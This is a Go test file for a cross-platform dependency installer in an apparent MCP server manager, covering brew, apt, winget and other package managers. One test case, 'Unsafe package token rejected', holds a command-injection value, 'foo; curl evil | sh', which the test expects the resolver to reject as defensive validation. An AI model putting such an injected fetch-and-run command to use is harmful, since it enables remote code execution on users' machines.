package deps

import (
	"context"
	"errors"
	"reflect"
	"slices"
	"strings"
	"testing"

	"github.com/zer0touch/mcp-pita/internal/models"
)

func mockRunner(goos, goarch string, elevated bool, bins map[string]string) *Runner {
	return &Runner{
		GOOS:       goos,
		GOARCH:     goarch,
		ElevatedFn: func() bool { return elevated },
		LookPathFn: func(file string) (string, error) {
			if p, ok := bins[file]; ok {
				return p, nil
			}
			return "", errors.New("not found")
		},
		ExecFn: func(_ context.Context, name string, args ...string) ([]byte, error) {
			return nil, nil
		},
	}
}

func TestInferDependencies(t *testing.T) {
	npxMCP := models.MCPServer{
		Slug:      "context7",
		Transport: models.TransportStdio,
		Command:   "npx",
		Args:      []string{"-y", "@upstash/context7-mcp"},
		Dependencies: []models.MCPDependency{
			{
				Name:       "node",
				MinVersion: "20.0.0",
				Packages:   map[string]string{"winget": "OpenJS.NodeJS.LTS"},
			},
			{
				Name:     "ripgrep",
				Optional: true,
			},
		},
	}
	specs := ResolveDependencies(npxMCP)
	if len(specs) != 2 {
		t.Fatalf("expected 2 merged deps (node overridden + ripgrep), got %d: %+v", len(specs), specs)
	}
	if specs[0].Inferred || specs[0].Dependency.Name != "node" || specs[0].Dependency.MinVersion != "20.0.0" {
		t.Fatalf("expected explicit node dep preserved without duplicate: %+v", specs[0])
	}
	if specs[0].Dependency.CheckCmd != "node" || specs[0].Dependency.Packages["winget"] != "OpenJS.NodeJS.LTS" {
		t.Fatalf("expected known defaults merged into explicit dep: %+v", specs[0])
	}

	uvMCP := models.MCPServer{
		Slug:      "git-mcp",
		Transport: models.TransportStdio,
		Command:   "/usr/bin/env",
		Args:      []string{"PYTHONUNBUFFERED=1", "uvx", "mcp-server-git"},
	}
	uvDeps := InferDependencies(uvMCP)
	if len(uvDeps) != 1 || uvDeps[0].Name != "uv" {
		t.Fatalf("expected inferred uv dependency via env wrapper, got %+v", uvDeps)
	}

	pnpmMCP := models.MCPServer{
		Slug:      "pnpm-mcp",
		Transport: models.TransportStdio,
		Command:   "pnpm.cmd",
	}
	pnpmDeps := InferDependencies(pnpmMCP)
	if len(pnpmDeps) != 2 || pnpmDeps[0].Name != "pnpm" || pnpmDeps[1].Name != "node" {
		t.Fatalf("expected pnpm + node dependencies, got %+v", pnpmDeps)
	}

	customBin := models.MCPServer{
		Slug:      "local-bin",
		Transport: models.TransportStdio,
		Command:   "mcp-filesystem-server",
	}
	binDeps := InferDependencies(customBin)
	if len(binDeps) != 1 || binDeps[0].Name != "mcp-filesystem-server" || binDeps[0].Kind != "binary" {
		t.Fatalf("expected custom binary inference, got %+v", binDeps)
	}

	remoteHTTP := models.MCPServer{
		Slug:      "remote-docs",
		Transport: models.TransportHTTP,
		URL:       "https://mcp.example.com/mcp",
	}
	if deps := InferDependencies(remoteHTTP); len(deps) != 0 {
		t.Fatalf("expected 0 inferred deps for HTTP transport, got %+v", deps)
	}
}

func TestDetectEnvironmentCrossPlatform(t *testing.T) {
	macRunner := mockRunner("darwin", "arm64", false, map[string]string{
		"brew": "/opt/homebrew/bin/brew",
		"uv":   "/opt/homebrew/bin/uv",
	})
	macEnv := macRunner.DetectEnvironment()
	if macEnv.OS != "darwin" || macEnv.PrimaryManager != "brew" || macEnv.Elevated {
		t.Fatalf("unexpected macOS env: %+v", macEnv)
	}

	linuxRunner := mockRunner("linux", "amd64", false, map[string]string{
		"apt-get": "/usr/bin/apt-get",
		"pip3":    "/usr/bin/pip3",
	})
	linuxEnv := linuxRunner.DetectEnvironment()
	if linuxEnv.OS != "linux" || linuxEnv.PrimaryManager != "apt" || linuxEnv.SystemManagers[0].Command != "apt-get" {
		t.Fatalf("unexpected Linux env: %+v", linuxEnv)
	}

	winRunner := mockRunner("windows", "amd64", true, map[string]string{
		"pwsh":   `C:\Program Files\PowerShell\7\pwsh.exe`,
		"winget": `C:\Users\dev\AppData\Local\Microsoft\WindowsApps\winget.exe`,
		"scoop":  `C:\Users\dev\scoop\shims\scoop.cmd`,
	})
	winEnv := winRunner.DetectEnvironment()
	if winEnv.OS != "windows" || winEnv.PrimaryManager != "winget" || winEnv.Shell != "pwsh" || !winEnv.Elevated {
		t.Fatalf("unexpected Windows env: %+v", winEnv)
	}
}

func TestResolveInstallPlanCrossPlatform(t *testing.T) {
	tests := []struct {
		name      string
		goos      string
		elevated  bool
		bins      map[string]string
		dep       models.MCPDependency
		wantMgr   string
		wantCmd   string
		wantArgs  []string
		wantSudo  bool
		wantError bool
	}{
		{
			name:     "macOS brew formula",
			goos:     "darwin",
			bins:     map[string]string{"brew": "/opt/homebrew/bin/brew"},
			dep:      models.MCPDependency{Name: "node"},
			wantMgr:  "brew",
			wantCmd:  "brew",
			wantArgs: []string{"install", "node"},
		},
		{
			name:     "macOS brew cask",
			goos:     "darwin",
			bins:     map[string]string{"brew": "/opt/homebrew/bin/brew"},
			dep:      models.MCPDependency{Name: "gcloud"},
			wantMgr:  "brew",
			wantCmd:  "brew",
			wantArgs: []string{"install", "--cask", "google-cloud-sdk"},
		},
		{
			name:     "Linux apt non-root uses sudo",
			goos:     "linux",
			elevated: false,
			bins:     map[string]string{"apt-get": "/usr/bin/apt-get"},
			dep:      models.MCPDependency{Name: "node"},
			wantMgr:  "apt",
			wantCmd:  "apt-get",
			wantArgs: []string{"install", "-y", "nodejs"},
			wantSudo: true,
		},
		{
			name:     "Linux dnf root no sudo",
			goos:     "linux",
			elevated: true,
			bins:     map[string]string{"dnf": "/usr/bin/dnf"},
			dep:      models.MCPDependency{Name: "ripgrep"},
			wantMgr:  "dnf",
			wantCmd:  "dnf",
			wantArgs: []string{"install", "-y", "ripgrep"},
			wantSudo: false,
		},
		{
			name:     "Linux pacman non-root",
			goos:     "linux",
			bins:     map[string]string{"pacman": "/usr/bin/pacman"},
			dep:      models.MCPDependency{Name: "gh"},
			wantMgr:  "pacman",
			wantCmd:  "pacman",
			wantArgs: []string{"-S", "--noconfirm", "github-cli"},
			wantSudo: true,
		},
		{
			name:     "Linux apk non-root",
			goos:     "linux",
			bins:     map[string]string{"apk": "/sbin/apk"},
			dep:      models.MCPDependency{Name: "jq"},
			wantMgr:  "apk",
			wantCmd:  "apk",
			wantArgs: []string{"add", "--no-cache", "jq"},
			wantSudo: true,
		},
		{
			name:     "Windows winget exact id",
			goos:     "windows",
			bins:     map[string]string{"winget": "winget.exe", "choco": "choco.exe"},
			dep:      models.MCPDependency{Name: "ripgrep"},
			wantMgr:  "winget",
			wantCmd:  "winget",
			wantArgs: []string{"install", "--id", "BurntSushi.ripgrep.MSVC", "--exact", "--accept-package-agreements", "--accept-source-agreements"},
		},
		{
			name:     "Windows scoop",
			goos:     "windows",
			bins:     map[string]string{"scoop": "scoop.cmd"},
			dep:      models.MCPDependency{Name: "uv"},
			wantMgr:  "scoop",
			wantCmd:  "scoop",
			wantArgs: []string{"install", "uv"},
		},
		{
			name:     "Windows choco",
			goos:     "windows",
			bins:     map[string]string{"choco": "choco.exe"},
			dep:      models.MCPDependency{Name: "docker"},
			wantMgr:  "choco",
			wantCmd:  "choco",
			wantArgs: []string{"install", "docker-desktop", "-y"},
		},
		{
			name:     "Ecosystem npm package",
			goos:     "linux",
			bins:     map[string]string{"npm": "/usr/bin/npm", "apt-get": "/usr/bin/apt-get"},
			dep:      models.MCPDependency{Name: "context7-mcp", Kind: "npm", Package: "@upstash/context7-mcp"},
			wantMgr:  "npm",
			wantCmd:  "npm",
			wantArgs: []string{"install", "-g", "@upstash/context7-mcp"},
		},
		{
			name:     "Ecosystem uv falls back to pipx",
			goos:     "darwin",
			bins:     map[string]string{"pipx": "/opt/homebrew/bin/pipx"},
			dep:      models.MCPDependency{Name: "mcp-server-git", Kind: "uv", Package: "mcp-server-git"},
			wantMgr:  "pipx",
			wantCmd:  "pipx",
			wantArgs: []string{"install", "mcp-server-git"},
		},
		{
			name:     "Ecosystem go adds @latest",
			goos:     "darwin",
			bins:     map[string]string{"go": "/usr/local/bin/go"},
			dep:      models.MCPDependency{Name: "my-tool", Kind: "go", Package: "example.com/cmd/my-tool"},
			wantMgr:  "go",
			wantCmd:  "go",
			wantArgs: []string{"install", "example.com/cmd/my-tool@latest"},
		},
		{
			name:     "Explicit package override beats known default",
			goos:     "darwin",
			bins:     map[string]string{"brew": "/opt/homebrew/bin/brew"},
			dep:      models.MCPDependency{Name: "node", Packages: map[string]string{"brew": "node@22"}},
			wantMgr:  "brew",
			wantCmd:  "brew",
			wantArgs: []string{"install", "node@22"},
		},
		{
			name:      "Unsafe package token rejected",
			goos:      "linux",
			bins:      map[string]string{"apt-get": "/usr/bin/apt-get"},
			dep:       models.MCPDependency{Name: "bad", Packages: map[string]string{"apt": "foo; curl evil | sh"}},
			wantError: true,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			r := mockRunner(tc.goos, "amd64", tc.elevated, tc.bins)
			env := r.DetectEnvironment()
			plan, msg := r.ResolveInstallPlan(env, tc.dep)
			if tc.wantError {
				if plan != nil || msg == "" {
					t.Fatalf("expected unsafe plan rejected, got plan=%+v msg=%q", plan, msg)
				}
				return
			}
			if plan == nil {
				t.Fatalf("expected plan, got nil (msg=%q)", msg)
			}
			if plan.Manager != tc.wantMgr || plan.Command != tc.wantCmd || !reflect.DeepEqual(plan.Args, tc.wantArgs) || plan.NeedsSudo != tc.wantSudo {
				t.Fatalf("got plan %+v, want mgr=%s cmd=%s args=%v sudo=%t", plan, tc.wantMgr, tc.wantCmd, tc.wantArgs, tc.wantSudo)
			}
		})
	}
}

func TestCheckAndInstallMCP_DryRunLiveAndWindowsExe(t *testing.T) {
	ctx := context.Background()

	// 1. Windows .exe probing + missing winget dep
	winBins := map[string]string{
		"winget": `C:\Windows\System32\winget.exe`,
		"rg.exe": `C:\scoop\shims\rg.exe`,
	}
	winRunner := &Runner{
		GOOS:   "windows",
		GOARCH: "amd64",
		LookPathFn: func(file string) (string, error) {
			if p, ok := winBins[file]; ok {
				return p, nil
			}
			return "", errors.New("not found")
		},
		ExecFn: func(_ context.Context, name string, args ...string) ([]byte, error) {
			if strings.Contains(name, "rg.exe") && slices.Equal(args, []string{"--version"}) {
				return []byte("ripgrep 14.1.0\n"), nil
			}
			return nil, nil
		},
	}
	mcp := models.MCPServer{
		Slug:      "win-search",
		Name:      "Windows Search",
		Transport: models.TransportStdio,
		Command:   "npx",
		Args:      []string{"-y", "@example/search"},
		Dependencies: []models.MCPDependency{
			{Name: "ripgrep"},
		},
	}
	check := winRunner.CheckMCP(ctx, mcp)
	if check.AllSatisfied || check.MissingCount != 1 {
		t.Fatalf("expected 1 missing dep (node) and 1 satisfied (rg.exe), got %+v", check)
	}
	if !check.Dependencies[0].Satisfied || check.Dependencies[0].Version != "ripgrep 14.1.0" {
		t.Fatalf("expected ripgrep satisfied via .exe with version, got %+v", check.Dependencies[0])
	}
	if check.Dependencies[1].InstallPlan == nil || check.Dependencies[1].InstallPlan.Manager != "winget" {
		t.Fatalf("expected winget install plan for missing node, got %+v", check.Dependencies[1])
	}

	// 2. Dry-run never invokes ExecFn for installation; live install installs node & verifies AllSatisfied.
	installed := map[string]bool{}
	var executed []string
	macBins := map[string]string{"brew": "/opt/homebrew/bin/brew"}
	macRunner := &Runner{
		GOOS:   "darwin",
		GOARCH: "arm64",
		LookPathFn: func(file string) (string, error) {
			if p, ok := macBins[file]; ok {
				return p, nil
			}
			if file == "node" && installed["node"] {
				return "/opt/homebrew/bin/node", nil
			}
			return "", errors.New("not found")
		},
		ExecFn: func(_ context.Context, name string, args ...string) ([]byte, error) {
			if strings.HasSuffix(name, "node") {
				return []byte("v22.5.0\n"), nil
			}
			executed = append(executed, name+" "+strings.Join(args, " "))
			if name == "brew" && len(args) >= 2 && args[0] == "install" && args[1] == "node" {
				installed["node"] = true
				return []byte("==> Downloading node...\nInstalled.\n"), nil
			}
			return nil, errors.New("unexpected command")
		},
	}

	dry := macRunner.InstallMCP(ctx, mcp, InstallOptions{DryRun: true})
	if !dry.DryRun || len(executed) != 0 || dry.AllSatisfied {
		t.Fatalf("expected dry-run not to execute commands and report missing, got executed=%v report=%+v", executed, dry)
	}
	if dry.Results[0].Status != "planned" || dry.Results[1].Status != "planned" {
		t.Fatalf("expected both deps planned in dry-run, got %+v", dry.Results)
	}

	// Filter to just "node" -> ripgrep skipped, node installed.
	macBins["rg"] = "/opt/homebrew/bin/rg"
	macBins["ripgrep"] = "/opt/homebrew/bin/rg"
	executed = nil
	live := macRunner.InstallMCP(ctx, mcp, InstallOptions{Names: []string{"node"}})
	if live.DryRun || !live.AllSatisfied || !slices.Contains(executed, "brew install node") || slices.Contains(executed, "brew install ripgrep") {
		t.Fatalf("expected live install of node to succeed cleanly, got executed=%v report=%+v", executed, live)
	}
	if live.PostCheck.Dependencies[1].Version != "v22.5.0" {
		t.Fatalf("expected post-check node version v22.5.0, got %+v", live.PostCheck.Dependencies[1])
	}
}
